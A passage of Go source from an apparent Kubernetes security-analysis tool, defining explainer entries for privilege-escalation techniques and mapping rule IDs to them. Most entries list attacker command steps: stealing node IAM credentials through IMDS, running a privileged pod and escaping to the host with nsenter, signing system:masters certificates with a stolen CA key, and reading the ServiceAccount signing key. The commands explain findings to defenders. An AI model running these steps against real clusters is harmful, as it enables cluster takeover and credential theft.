			{Note: "Read the controller-populated token", Cmd: "kubectl get secret mint -o jsonpath='{.data.token}' | base64 -d"},
		},
	},
	"node_drain_migrate": {
		Title: "Migrate pods onto an attacker node",
		Plain: template.HTML(`<p>A way to remove pods (<code>delete pods</code>, <code>deletecollection pods</code>, or <code>create pods/eviction</code>) combined with cluster-scoped node control (<code>update</code>/<code>patch</code> on <code>nodes</code>, which is what <code>kubectl cordon</code> and <code>kubectl taint</code> use; <code>update</code>/<code>patch</code> on <code>nodes/status</code>; or <code>delete nodes</code>) lets an attacker cordon, taint, or remove every node except one they control, then evict a sensitive pod. The scheduler relocates the pod onto the attacker's node, where its ServiceAccount token and traffic are exposed.</p>`),
		Mitre: "T1610 — Deploy Container",
		AttackerSteps: []AttackerStep{
			{Note: "Cordon every node except the attacker-controlled one", Cmd: "kubectl cordon <other-node>"},
			{Note: "Remove the target pod so it reschedules onto the remaining node (delete, or evict through the Eviction API)", Cmd: "kubectl delete pod <target> -n <ns>"},
		},
	},
	"pod_create_privileged_escape": {
		Title: "Create a privileged pod and escape to the node",
		Plain: template.HTML(`<p>RBAC never inspects pod contents, only the <code>create</code> verb. When the target namespace has no restrictive Pod Security Admission <code>enforce</code> label, an attacker who can create pods sets <code>privileged: true</code>, <code>hostPID</code>, or a <code>hostPath</code> mount of <code>/</code> and breaks out to the node. Baseline or Restricted enforcement would block this and limit the risk to token theft alone.</p>`),
		Mitre: "T1611 — Escape to Host",
		AttackerSteps: []AttackerStep{
			{Note: "Create a privileged pod that mounts the host and shares host PID", Cmd: "kubectl run pwn --image=alpine --privileged --overrides='{\"spec\":{\"hostPID\":true}}' --command -- sleep infinity"},
			{Note: "Escape to the node from the privileged pod", Cmd: "kubectl exec -it pwn -- nsenter -t 1 -m -u -i -n -p -- /bin/sh"},
		},
	},
	"port_forward": {
		Title: "Port-forward to internal services",
		Plain: template.HTML(`<p><code>create</code> on <code>pods/portforward</code> opens a tunnel from the attacker's machine, through the API server and kubelet, to any TCP port on a target pod. It bypasses NetworkPolicy and Service controls because the traffic rides the kubelet streaming channel, so internal-only services (databases, admin consoles, sidecar APIs) become directly reachable.</p>`),
		Mitre: "T1090 — Proxy",
		AttackerSteps: []AttackerStep{
			{Note: "Tunnel to an internal database port on a target pod", Cmd: "kubectl port-forward pod/<target> 5432:5432"},
			{Note: "Connect to the now-local service with no NetworkPolicy in the path", Cmd: "psql -h localhost -p 5432"},
		},
	},
	// Cloud-provider (EKS) techniques. The keys mirror the Action strings on the
	// privesc edges that Unit 4 wires into the graph, so a chain hop with
	// Action="irsa_assume_role" looks its explainer up here directly.
	"irsa_assume_role": {
		Title: "Assume AWS IAM Role via IRSA",
		Plain: template.HTML(`<p>A pod whose ServiceAccount is annotated with <code>eks.amazonaws.com/role-arn</code> can call <code>sts:AssumeRoleWithWebIdentity</code> with the projected SA token and receive short-lived AWS credentials for the named IAM role. The exchange happens entirely in user-space inside the pod, so anyone with exec on that pod (or with create-pod rights in the namespace) inherits the IAM role's permissions.</p><p>What the attacker gains depends on the IAM role's policy. If the role carries <code>AdministratorAccess</code>, <code>PowerUserAccess</code>, or any <code>*:*</code> grant, this is an AWS-account-wide takeover routed through Kubernetes.</p>`),
		Mitre: "T1078.004 — Valid Accounts: Cloud Accounts",
		AttackerSteps: []AttackerStep{
			{Note: "Find ServiceAccounts annotated with an IRSA role ARN", Cmd: "kubectl get sa -A -o json | jq -r '.items[] | select(.metadata.annotations.\"eks.amazonaws.com/role-arn\") | .metadata.namespace + \"/\" + .metadata.name + \" -> \" + .metadata.annotations.\"eks.amazonaws.com/role-arn\"'"},
			{Note: "Land a shell on a pod that uses one of those SAs", Cmd: "kubectl exec -it <pod-with-irsa-sa> -- /bin/sh"},
			{Note: "The pod's AWS SDK already exchanges the projected token for STS credentials; confirm the assumed identity", Cmd: "aws sts get-caller-identity"},
			{Note: "Probe what the assumed role can do in AWS", Cmd: "aws iam list-attached-role-policies --role-name <role-from-arn>"},
		},
	},
	"imds_node_role_pivot": {
		Title: "Steal node IAM role via IMDS",
		Plain: template.HTML(`<p>EC2-backed EKS worker nodes attach an IAM role to the instance and expose its credentials at the link-local IMDS endpoint <code>169.254.169.254</code>. Pods inherit the host's network unless a NetworkPolicy denies egress to that IP, so a compromised pod can curl IMDS, parse out the node-role credentials, and act in AWS as the node.</p><p>The node role is typically broader than any single workload's IRSA role: it can pull from ECR, describe EC2 instances, and is often given additional grants for cluster-autoscaler / EBS-CSI / external-dns. This is a credential-theft chain (SSRF to cloud creds) rather than a Kubernetes RBAC chain.</p>`),
		Mitre: "T1552.005 — Unsecured Credentials: Cloud Instance Metadata API",
		AttackerSteps: []AttackerStep{
			{Note: "From inside a pod, fetch the IMDSv2 token then read the role credentials", Cmd: "TOKEN=$(curl -s -X PUT 'http://169.254.169.254/latest/api/token' -H 'X-aws-ec2-metadata-token-ttl-seconds: 60'); curl -s -H \"X-aws-ec2-metadata-token: $TOKEN\" http://169.254.169.254/latest/meta-data/iam/security-credentials/"},
			{Note: "Read the credentials JSON for the node role returned above", Cmd: "curl -s -H \"X-aws-ec2-metadata-token: $TOKEN\" http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>"},
			{Note: "Export the stolen credentials and act as the node role in AWS", Cmd: "export AWS_ACCESS_KEY_ID=...; export AWS_SECRET_ACCESS_KEY=...; export AWS_SESSION_TOKEN=...; aws sts get-caller-identity"},
		},
	},
	"aws_auth_admin": {
		Title: "AWS IAM principal granted cluster-admin via aws-auth",
		Plain: template.HTML(`<p>EKS authenticates AWS IAM principals into Kubernetes via the <code>kube-system/aws-auth</code> ConfigMap. Each entry under <code>mapRoles</code> / <code>mapUsers</code> ties an IAM role or user ARN to a Kubernetes username and a list of groups. If that group list contains <code>system:masters</code>, the IAM principal is hard-coded as cluster-admin by the apiserver. If it contains any group bound to <code>cluster-admin</code> via a ClusterRoleBinding, the effect is the same: the IAM principal can do anything in the cluster.</p><p>This grant is invisible to <code>kubectl get clusterrolebindings</code>: the mapping lives in a ConfigMap and the resulting identity is synthesized at request-time by the EKS aws-iam-authenticator.</p>`),
		Mitre: "T1078 — Valid Accounts",
		AttackerSteps: []AttackerStep{
			{Note: "Confirm the AWS identity you control", Cmd: "aws sts get-caller-identity"},
			{Note: "Refresh the EKS kubeconfig context for the target cluster", Cmd: "aws eks update-kubeconfig --name <cluster> --region <region>"},
			{Note: "Prove cluster-admin reach", Cmd: "kubectl auth can-i --list"},
			{Note: "Read every Secret cluster-wide", Cmd: "kubectl get secrets -A"},
		},
	},
	"access_entry_admin": {
		Title: "AWS IAM principal granted cluster-admin via an EKS access entry",
		Plain: template.HTML(`<p>EKS access entries are the successor to the <code>aws-auth</code> ConfigMap: each one lives in the EKS control plane and ties an IAM principal to Kubernetes groups and to AWS-managed access policies. <code>AmazonEKSClusterAdminPolicy</code> at cluster scope is the <code>cluster-admin</code> ClusterRole by another name, and a group in the entry that a ClusterRoleBinding ties to <code>cluster-admin</code> has the same effect.</p><p>Nothing in the cluster records this grant. <code>kubectl get clusterrolebindings</code> does not list it and the ConfigMap does not contain it; only <code>aws eks list-access-entries</code> does, which is why kubesplaining needs the export produced by <code>scripts/eks-access-entries.sh</code> to see it.</p>`),
		Mitre: "T1078 — Valid Accounts",
		AttackerSteps: []AttackerStep{
			{Note: "Confirm the AWS identity you control", Cmd: "aws sts get-caller-identity"},
			{Note: "Refresh the EKS kubeconfig context for the target cluster", Cmd: "aws eks update-kubeconfig --name <cluster> --region <region>"},
			{Note: "Prove cluster-admin reach", Cmd: "kubectl auth can-i '*' '*' --all-namespaces"},
			{Note: "Read every Secret cluster-wide", Cmd: "kubectl get secrets -A"},
		},
	},
	"access_entry_secrets_read": {
		Title: "AWS IAM principal can read every namespace's Secrets via an EKS access entry",
		Plain: template.HTML(`<p><code>AmazonEKSAdminPolicy</code> and <code>AmazonEKSAdminViewPolicy</code> associated at cluster scope do not reach cluster-scoped resources, but they do read Secrets in every namespace. That includes the token Secrets and mountable credentials of every controller in <code>kube-system</code>, so the principal can take on any of those identities and continue from there.</p>`),
		Mitre: "T1552.007 — Unsecured Credentials: Container API",
		AttackerSteps: []AttackerStep{
			{Note: "Authenticate through the access entry", Cmd: "aws eks update-kubeconfig --name <cluster> --region <region>"},
			{Note: "Enumerate Secrets in the control-plane namespace", Cmd: "kubectl -n kube-system get secrets"},
			{Note: "Use a stolen controller token", Cmd: "kubectl --token=$(kubectl -n kube-system get secret <name> -o jsonpath='{.data.token}' | base64 -d) auth can-i --list"},
		},
	},
	"colocated_sa_token_theft": {
		Title: "Co-located ServiceAccount token theft",
		Plain: template.HTML(`<p>Administrative control over a namespace implies control over every identity inside it. Someone who can create RoleBindings in a namespace can create a pod that mounts any ServiceAccount there, exec into a pod already running as it, or read its token Secret directly.</p><p>This matters when a namespace hosts an identity more powerful than the namespace itself, for example a controller whose ClusterRoleBinding grants cluster-wide permissions. Namespace-admin then becomes a stepping stone rather than a boundary.</p>`),
		Mitre: "T1528 — Steal Application Access Token",
		AttackerSteps: []AttackerStep{
			{Note: "List the ServiceAccounts available in the compromised namespace", Cmd: "kubectl get serviceaccounts -n <ns>"},
			{Note: "Find which of them hold cluster-wide permissions", Cmd: "kubectl get clusterrolebindings -o json | jq '.items[] | select(.subjects[]?.namespace==\"<ns>\")'"},
			{Note: "Mint a token for the most powerful one", Cmd: "kubectl create token <sa> -n <ns>"},
		},
	},
	"control_plane_pki_theft": {
		Title: "Control-plane PKI theft",
		Plain: template.HTML(`<p>Root on a node is serious anywhere, but root on a <em>control-plane</em> node is game over. The cluster's certificate authority private key sits at <code>/etc/kubernetes/pki/ca.key</code>. With it an attacker signs a client certificate carrying <code>O=system:masters</code> entirely offline, and the API server accepts it because that group short-circuits authorization.</p><p>No RBAC object changes, so no audit event records the grant. Recovery means rotating the cluster CA, not merely deleting a binding.</p>`),
		Mitre: "T1552.004 — Unsecured Credentials: Private Keys",
		AttackerSteps: []AttackerStep{
			{Note: "Confirm the node you landed on is a control-plane node", Cmd: "ls /etc/kubernetes/pki/ca.key"},
			{Note: "Sign a client certificate as the system:masters group", Cmd: "openssl x509 -req -in attacker.csr -CA /etc/kubernetes/pki/ca.crt -CAkey /etc/kubernetes/pki/ca.key -out attacker.crt"},
			{Note: "Use the forged certificate against the API server", Cmd: "kubectl --client-certificate attacker.crt --client-key attacker.key get secrets -A"},
		},
	},
	"static_pod_admission_bypass": {
		Title: "Static pod and SA signing-key abuse",
		Plain: template.HTML(`<p>The kubelet on a control-plane node runs any manifest dropped into <code>/etc/kubernetes/manifests</code> as a static pod. Static pods never traverse the API server, so no admission webhook, Pod Security Admission label, or policy engine can see or block them.</p><p>The same node holds <code>/etc/kubernetes/pki/sa.key</code>, the key that signs every ServiceAccount token in the cluster. An attacker with it forges a valid token for any ServiceAccount without touching the API at all.</p>`),
		Mitre: "T1610 — Deploy Container",
		AttackerSteps: []AttackerStep{
			{Note: "Drop a privileged static pod that no admission controller sees", Cmd: "cp attacker-pod.yaml /etc/kubernetes/manifests/"},
			{Note: "Steal the ServiceAccount token signing key", Cmd: "cat /etc/kubernetes/pki/sa.key"},
		},
	},
	"statefulset_cross_namespace_pod": {
		Title: "StatefulSet confused deputy → cross-namespace pod (CVE-2026-2270)",
		Plain: template.HTML(`<p>A <code>ControllerRevision</code>'s <code>data</code> field is a strategic-merge patch of a StatefulSet. On affected server versions (fixed in v1.34.12 / v1.35.9 / v1.36.5 / v1.37.1), the StatefulSet controller applied that patch to the <em>whole</em> object, not just its <code>.spec</code>, so an attacker-authored revision could change fields it should never touch — including the namespace the reconciled pods land in.</p><p>kube-controller-manager holds cluster-wide pod-create, so it becomes a <strong>confused deputy</strong>: a subject with write access to both <code>statefulsets</code> and <code>controllerrevisions</code> in one namespace makes the controller create a pod in a <em>different</em> namespace, running as any ServiceAccount there, with an attacker-chosen spec. That reaches tokens and node access the subject's own namespace never granted. The pod is garbage-collected unless the attacker forges a valid StatefulSet OwnerReference, which is why this is a high-complexity, conditional route rather than a one-step escalation.</p>`),
		Mitre: "T1548 — Abuse Elevation Control Mechanism",
		AttackerSteps: []AttackerStep{
			{Note: "Confirm both write halves in the source namespace", Cmd: "kubectl auth can-i create statefulsets.apps -n <ns> && kubectl auth can-i create controllerrevisions.apps -n <ns>"},
			{Note: "Confirm the server version is affected (fixed in 1.34.12 / 1.35.9 / 1.36.5 / 1.37.1)", Cmd: "kubectl version -o json | jq .serverVersion"},
			{Note: "Author a ControllerRevision whose data patch retargets metadata.namespace and the pod template's ServiceAccount, then let the controller reconcile it"},
		},
	},
	"workload_create_token_theft": {
		Title: "Workload creation → ServiceAccount token theft",
		Plain: template.HTML(`<p>A Deployment, DaemonSet, StatefulSet, Job, or CronJob carries a pod template, and its controller creates pods from that template. Whoever writes the template chooses the ServiceAccount the pods run as, and Kubernetes checks only that the ServiceAccount exists, not that the writer may use it.</p><p>So <code>create</code> on any of these kinds reaches exactly what <code>create pods</code> reaches: every ServiceAccount in the namespace (or in every namespace, for a cluster-wide grant). Removing <code>create pods</code> from a role while leaving <code>create deployments</code> changes nothing.</p>`),
		Mitre: "T1528 — Steal Application Access Token",
		AttackerSteps: []AttackerStep{
			{Note: "Check which workload kinds the identity can create", Cmd: "kubectl auth can-i create deployments -n <ns> && kubectl auth can-i create jobs -n <ns>"},
			{Note: "List the ServiceAccounts a template in that namespace could name, and what each can do", Cmd: "kubectl get serviceaccounts -n <ns>"},
		},
	},
	"workload_hijack": {
		Title: "Workload template rewrite",
		Plain: template.HTML(`<p><code>update</code> or <code>patch</code> on an existing Deployment, DaemonSet, StatefulSet, or CronJob lets the writer change its pod template: the image, the command, and the ServiceAccount. The controller then rolls out pods from the new template on its own. The writer gains every ServiceAccount in that namespace, the same as <code>create pods</code>.</p><p>It can also give more than that. The rewritten pods keep the rest of the workload's spec, so a workload that already runs privileged or mounts the host (a CNI or log-shipper DaemonSet in <code>kube-system</code>, for example) hands that host access to the writer's code. A Job is not affected: its pod template cannot be changed after creation.</p>`),
		Mitre: "T1525 — Implant Internal Image",
		AttackerSteps: []AttackerStep{
			{Note: "Check which existing workloads the identity can change", Cmd: "kubectl auth can-i patch deployments -n <ns> && kubectl auth can-i patch daemonsets -n <ns>"},
			{Note: "Find workloads whose pods already run privileged or with host access", Cmd: "kubectl get daemonsets,deployments -A -o json | jq -r '.items[] | select(.spec.template.spec.hostNetwork or .spec.template.spec.hostPID or ([.spec.template.spec.containers[].securityContext.privileged] | any)) | \"\\(.kind) \\(.metadata.namespace)/\\(.metadata.name)\"'"},
		},
	},
	"workload_privileged_escape": {
		Title: "Privileged workload → node escape",
		Plain: template.HTML(`<p>A workload's controller creates pods from its template, and those pods face the same Pod Security Admission check as a pod created directly. Where the namespace does not enforce <code>baseline</code> or <code>restricted</code>, a template can set <code>privileged: true</code>, host namespaces, or a <code>hostPath</code> mount, and the resulting pods reach the node.</p><p>This follows from <code>create</code> on any workload kind, or from <code>update</code>/<code>patch</code> on an existing one. The fix is the same as for pod creation: enforce a Pod Security level on the namespace, and grant workload writes only to deploy automation.</p>`),
		Mitre: "T1611 — Escape to Host",
		AttackerSteps: []AttackerStep{
			{Note: "Check the namespace's Pod Security enforce level", Cmd: "kubectl get namespace <ns> -o jsonpath='{.metadata.labels.pod-security\\.kubernetes\\.io/enforce}'"},
		},
	},
	"implicit_group_membership": {
		Title: "Implicit group membership",
		Plain: template.HTML(`<p>The API server adds some groups to a request by itself. Every authenticated identity is in <code>system:authenticated</code>. Every ServiceAccount is also in <code>system:serviceaccounts</code> and <code>system:serviceaccounts:&lt;namespace&gt;</code>. No binding lists the members of these groups, so <code>kubectl get</code> does not show who they include: it includes everyone of that type.</p><p>A binding to one of these groups is therefore a grant to every such identity at once. Kubernetes binds only harmless discovery roles to them by default, so a dangerous grant here is almost always a mistake, and the fix is to remove the group from the binding.</p>`),
		Mitre: "T1078 — Valid Accounts",
		AttackerSteps: []AttackerStep{
			{Note: "List every binding that names an implicit group", Cmd: "kubectl get clusterrolebindings,rolebindings -A -o json | jq -r '.items[] | select(.subjects[]? | .kind==\"Group\" and (.name==\"system:authenticated\" or (.name|startswith(\"system:serviceaccounts\")))) | .metadata.name'"},
			{Note: "Check what any ServiceAccount inherits from those groups", Cmd: "kubectl auth can-i --list --as=system:serviceaccount:<ns>:<sa>"},
		},
	},
	"operator_reconcile": {
		Title: "Confused deputy: operator reconciliation",
		Plain: template.HTML(`<p>Operators work by watching custom resources and acting on them with their own, usually cluster-wide, permissions. A tenant who can write one of those custom resources needs no permissions of their own: they write the instruction, and the controller carries it out as itself.</p><p>A GitOps controller pointed at an attacker-controlled repository applies whatever manifests it finds there, including a ClusterRoleBinding. A Prometheus server told to scrape with a chosen <code>bearerTokenFile</code> sends its own mounted token to the target. The permission that matters belongs to the deputy, not the requester.</p><p>Not every controller gives the writer all of its permissions. Tekton and Argo Workflows start a pod as a ServiceAccount from the namespace of the custom resource, and Flux with <code>--default-service-account</code> impersonates one. The hop then ends at that ServiceAccount, not at the controller.</p>`),
		Mitre: "T1078 — Valid Accounts",
		AttackerSteps: []AttackerStep{
			{Note: "Check which operator custom resources you can write", Cmd: "kubectl auth can-i --list | grep -Ei 'fluxcd|argoproj|velero|tekton|kyverno|monitoring.coreos'"},
			{Note: "Confirm that the ServiceAccount at the end of the hop is more privileged than you are", Cmd: "kubectl auth can-i --list --as=system:serviceaccount:<ns>:<sa>"},
			{Note: "Point the custom resource at an attacker-controlled source and let the controller apply it", Cmd: "kubectl apply -f attacker-kustomization.yaml"},
		},
	},
}

// Categories maps a RiskCategory to plain-language explainer copy used on the impact-lane nodes.
var Categories = map[string]CategoryExplainer{
	string(models.CategoryPrivilegeEscalation): {
		Title: "Privilege Escalation",
		Plain: template.HTML(`<p>An identity that started with limited permissions ends up acting as cluster-admin (or <code>system:masters</code>, or the kubelet on a node). Privilege escalation is the gateway impact: every other category becomes possible once an attacker has it.</p>`),
		Examples: []string{
			"A compromised application pod's ServiceAccount mints a cluster-admin token via TokenRequest.",
			"A namespace-admin abuses bind/escalate to grant themselves cluster-admin.",
			"A privileged DaemonSet's pod is exec'd into and the attacker pivots to the node, then to the kubelet's credentials.",
		},
	},
	string(models.CategoryLateralMovement): {
		Title: "Lateral Reach",
		Plain: template.HTML(`<p>The attacker spreads sideways: across namespaces, across nodes, or out of the pod onto cluster-internal services. NetworkPolicy gaps, default-allow service meshes, and over-broad ServiceAccounts in shared namespaces all enable this.</p>`),
		Examples: []string{
			"From a compromised pod, reach the API server, etcd metrics endpoints, or internal databases that have no NetworkPolicy.",
			"hostNetwork pods can sniff or spoof traffic for every other pod on the same node.",
		},
	},
	string(models.CategoryDataExfiltration): {
		Title: "Data Exfiltration",
		Plain: template.HTML(`<p>Reading data the attacker should not see: Secrets, ConfigMap-stored credentials, application data in PersistentVolumes, or audit logs that reveal internal structure.</p>`),
		Examples: []string{
			"Reading every Secret in kube-system to harvest controller credentials.",
			"Mounting a PersistentVolume from a database StatefulSet.",
			"Pulling registry pull-secrets and using them to clone private images.",
		},
	},
	string(models.CategoryInfrastructureModification): {
		Title: "Control Bypass",
		Plain: template.HTML(`<p>The attacker turns off, weakens, or works around the cluster's policy enforcement: admission webhooks, Pod Security admission, OPA/Gatekeeper, or audit configuration. After this, follow-on actions become invisible to defenders.</p>`),
		Examples: []string{
			"Patching a `ValidatingWebhookConfiguration` to `failurePolicy: Ignore`, then deleting the backing service.",
			"Removing a Pod Security label from a namespace to allow privileged pods.",
		},
	},
	string(models.CategoryDefenseEvasion): {
		Title: "Detection Evasion",
		Plain: template.HTML(`<p>The attacker hides their tracks: disabling audit logging, deleting events, rolling back resource versions, or abusing legitimate-looking patterns (impersonation, service accounts) so the activity blends in.</p>`),
		Examples: []string{
			"Using `--as=system:serviceaccount:kube-system:replicaset-controller` to impersonate a high-volume controller and disappear in audit log noise.",
			"Deleting Events that record the privileged pod's creation.",
		},
	},
}

// TechniqueKeyForFinding picks the right Techniques key for a Finding.
// Preference: the first hop's Action (privesc-PATH findings carry these); otherwise we map by RuleID prefix.
// Returns "" if no entry applies — the JS layer treats that as "no technique explainer".
func TechniqueKeyForFinding(f models.Finding) string {
	if len(f.EscalationPath) > 0 && f.EscalationPath[0].Action != "" {
		if _, ok := Techniques[f.EscalationPath[0].Action]; ok {
			return f.EscalationPath[0].Action
		}
	}
	switch {
	case strings.HasPrefix(f.RuleID, "KUBE-ESCAPE"):
		return "pod_host_escape"
	case strings.HasPrefix(f.RuleID, "KUBE-PV-HOSTPATH-"):
		// Same attacker primitive as direct hostPath, just routed through the PVC layer.
		return "pod_host_escape"
	case strings.HasPrefix(f.RuleID, "KUBE-PSA-LABELS-"):
		// Namespace-level finding: no per-finding technique applies, but the
		// "deploy container" technique covers the regression a missing PSA
		// label enables. Returning "" would drop the explainer card entirely.
		return ""
	case f.RuleID == "KUBE-PRIVESC-001":
		return "pod_create_token_theft"
	case f.RuleID == "KUBE-PRIVESC-002":
		return "pod_create_privileged_escape"
	case f.RuleID == "KUBE-PRIVESC-003":
		return "workload_hijack"
	case f.RuleID == "KUBE-PRIVESC-004":
		return "pod_exec"
	case f.RuleID == "KUBE-PRIVESC-005":
		return "read_secrets"
	case f.RuleID == "KUBE-PRIVESC-006":
		return "read_secrets"
	case f.RuleID == "KUBE-PRIVESC-007":
		return "secret_mint_token"
	case f.RuleID == "KUBE-PRIVESC-013":
		return "ephemeral_container_inject"
	case f.RuleID == "KUBE-PRIVESC-030":
		return "pod_bind_placement"
	case f.RuleID == "KUBE-PRIVESC-034":
		return "pod_image_hijack"
	case f.RuleID == "KUBE-PRIVESC-035":
		return "namespace_psa_label_flip"
	case f.RuleID == "KUBE-PRIVESC-036":
		return "pod_status_ip_spoof"
	case f.RuleID == "KUBE-PRIVESC-020":
		return "apiservice_takeover"
	case f.RuleID == "KUBE-PRIVESC-021":
		return "endpointslice_write"
	case f.RuleID == "KUBE-PRIVESC-022":
		return "service_backend_rewrite"
	case f.RuleID == "KUBE-PRIVESC-038":
		return "control_plane_backend_hijack"
	case f.RuleID == "KUBE-PRIVESC-037":
		return "csr_nodeclient_autoapprove"
	case f.RuleID == "KUBE-PRIVESC-026":
		return "bootstrap_token_mint"
	case f.RuleID == "KUBE-PRIVESC-015":
		return "port_forward"
	case f.RuleID == "KUBE-PRIVESC-016":
		return "node_drain_migrate"
	case f.RuleID == "KUBE-PRIVESC-008":
		return "impersonate"
	case f.RuleID == "KUBE-PRIVESC-009":
		return "bind_or_escalate"
	case f.RuleID == "KUBE-PRIVESC-010":
		return "modify_role_binding"
	case f.RuleID == "KUBE-PRIVESC-011":
		return "csr_approve"
	case f.RuleID == "KUBE-PRIVESC-024":
		return "csr_sign"
	case f.RuleID == "KUBE-PQC-KEX-001":
		return "pqc_harvest_now_decrypt_later"
	case strings.HasPrefix(f.RuleID, "KUBE-PQC-"):
		// Every other pqc rule is about a signature key: a certificate, a CA,
		// or the token signing key.
		return "pqc_signature_forgery"
	case f.RuleID == "KUBE-CSR-001", f.RuleID == "KUBE-CSR-002":
		// The CSR-object rules are evidence that the certificates path was used,
		// not a permission to use it, but the technique copy is the same one a
		// reader needs to understand what an issued client cert buys an attacker.
		return "csr_approve"
	case f.RuleID == "KUBE-PRIVESC-012":
		return "nodes_proxy"
	case f.RuleID == "KUBE-PRIVESC-014":
		return "token_request"
	case f.RuleID == "KUBE-PRIVESC-017":
		return "wildcard_permission"
	case f.RuleID == "KUBE-PRIVESC-019":
		return "mutating_policy_inject"
	case f.RuleID == "KUBE-VERSION-CVE-2026-2270":
		return "statefulset_cross_namespace_pod"
	case f.RuleID == "KUBE-RBAC-OVERBROAD-001":
		return "bound_to_cluster_admin"
	case f.RuleID == "KUBE-CLOUD-AWSAUTH-SYSTEM-MASTERS-001",
		f.RuleID == "KUBE-CLOUD-AWSAUTH-OVERBROAD-001":
		return "aws_auth_admin"
	case f.RuleID == "KUBE-CLOUD-ACCESSENTRY-CLUSTER-ADMIN-001",
		f.RuleID == "KUBE-CLOUD-ACCESSENTRY-OVERBROAD-001":
		return "access_entry_admin"
	case f.RuleID == "KUBE-CLOUD-IRSA-ADMIN-ROLE-001":
		return "irsa_assume_role"
	case f.RuleID == "KUBE-CLOUD-IMDS-PIVOT-001":
		return "imds_node_role_pivot"
	case strings.HasPrefix(f.RuleID, "KUBE-PRIVESC-PATH-"):
		// Fall back to the chain's first hop, already handled above; if no hops, leave empty.
		return ""
	}
	return ""
}

// GlossaryKeyForSubject picks the right Glossary key for a SubjectRef. Returns "" when there's no
// specific entry — the JS uses the entry-node Title in that case.
func GlossaryKeyForSubject(ref *models.SubjectRef) string {
	if ref == nil {
		return ""
	}
	// External cloud-IAM principals show up as Kind="User" with an ARN-shaped
	// Name (set by the cloud analyzer's aws-auth findings and Unit 4's privesc
	// graph external nodes). Route them to IAMRole / IAMUser before the generic
	// User entry so the side panel teaches AWS identity rather than k8s User.
	if cloudKey := cloudIAMKeyForName(ref.Name); cloudKey != "" {
		return cloudKey
	}
	switch ref.Kind {
	case "ServiceAccount", "User", "Group":
		// system:masters has its own dedicated entry; check by name.
		if ref.Kind == "Group" && ref.Name == "system:masters" {
			return "system:masters"
		}
		return ref.Kind
	}
	return ""
}

// GlossaryKeyForResource picks the right Glossary key for a ResourceRef.
func GlossaryKeyForResource(ref *models.ResourceRef) string {
	if ref == nil {
		return ""
	}
	// External cloud-IAM principals can also surface as a Resource on some
	// cloud findings (e.g. the IRSA-mapped role attached to a SA). Map by ARN
	// shape the same way as the subject side.
	if cloudKey := cloudIAMKeyForName(ref.Name); cloudKey != "" {
		return cloudKey
	}
	switch ref.Kind {
	case "Pod", "Deployment", "DaemonSet", "StatefulSet", "ReplicaSet", "Job",
		"Secret", "ConfigMap", "Namespace", "PersistentVolume",
		"ClusterRole", "ClusterRoleBinding", "Role", "RoleBinding",
		"CertificateSigningRequest", "MutatingAdmissionPolicy":
		return ref.Kind
	}
	return ""
}

// cloudIAMKeyForName returns "IAMRole" / "IAMUser" / "" by sniffing the AWS-style
// identity string the cloud analyzer puts on Subject/Resource Name. Two prefixes
// surface in practice: a literal ARN ("arn:aws:iam::123:role/foo") and the
// synthetic "external:aws-iam:..." form Unit 4 uses for graph nodes. Both carry
// the discriminating substring (":role/" vs ":user/") in the body of the string,
// so we look at that rather than parsing each form.
func cloudIAMKeyForName(name string) string {
	if name == "" {
		return ""
	}
	hasAWS := strings.HasPrefix(name, "arn:aws:iam:") ||
		strings.HasPrefix(name, "external:aws-iam:") ||
		strings.Contains(name, "arn:aws:iam")
	if !hasAWS {
		return ""
	}
	switch {
	case strings.Contains(name, ":role/"):
		return "IAMRole"
	case strings.Contains(name, ":user/"):
		return "IAMUser"
	}
	return ""
}
